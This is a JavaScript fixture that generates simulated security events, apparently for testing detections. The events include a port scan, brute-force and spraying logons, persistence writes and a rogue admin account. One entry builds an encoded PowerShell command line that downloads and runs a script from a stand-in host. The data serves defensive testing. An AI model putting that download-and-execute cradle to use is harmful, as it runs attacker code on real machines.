// Simulated events. IPs are from documentation ranges.
const SAMPLE = (() => {
  const out = [];
  const add = (sec, o) => out.push({ ts: new Date(Date.UTC(2027,0,2,9,0,sec)).toISOString(), ...o });
  const bad = '203.0.113.45';
  [21,22,23,80,443,445,1433,3306,3389,5985,8080].forEach((p,i) =>
    add(i, { host:'web-01', action:'connection', srcIp:bad, dstPort:p }));
  for (let i=0;i<10;i++) add(60+i*5, { host:'web-01', action:'logon_failure', user:'deploy', srcIp:bad });
  add(125, { host:'web-01', action:'logon_success', user:'deploy', srcIp:bad });
  add(200, { host:'web-01', action:'file_write', user:'deploy', process:'/usr/bin/bash', path:'/etc/cron.d/updater' });
  ['asha','ravi','neha','admin','test','svc'].forEach((u,i) =>
    add(300+i*8, { host:'dc-01', action:'logon_failure', eventId:4625, user:u, srcIp:'198.51.100.7' }));
  const ps = "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a.ps1')";
  const b64 = btoa([...ps].map(c => c + '\0').join(''));
  add(400, { host:'hr-pc-07', action:'process_start', eventId:4688, user:'ravi', parent:'winword.exe',
    process:'powershell.exe', commandLine:'powershell.exe -nop -enc ' + b64 });
  add(460, { host:'dc-01', action:'user_created', eventId:4720, user:'admin', target:'helpdesk2' });
  add(470, { host:'dc-01', action:'group_member_added', eventId:4732, user:'admin', target:'helpdesk2', group:'Administrators' });
  add(600, { host:'web-01', action:'file_write', user:'root', process:'/usr/bin/dpkg', path:'/etc/systemd/system/nginx.service' });
  add(700, { host:'hr-pc-07', action:'logon_success', eventId:4624, user:'neha', srcIp:'10.0.0.23' });
  return out;
})();
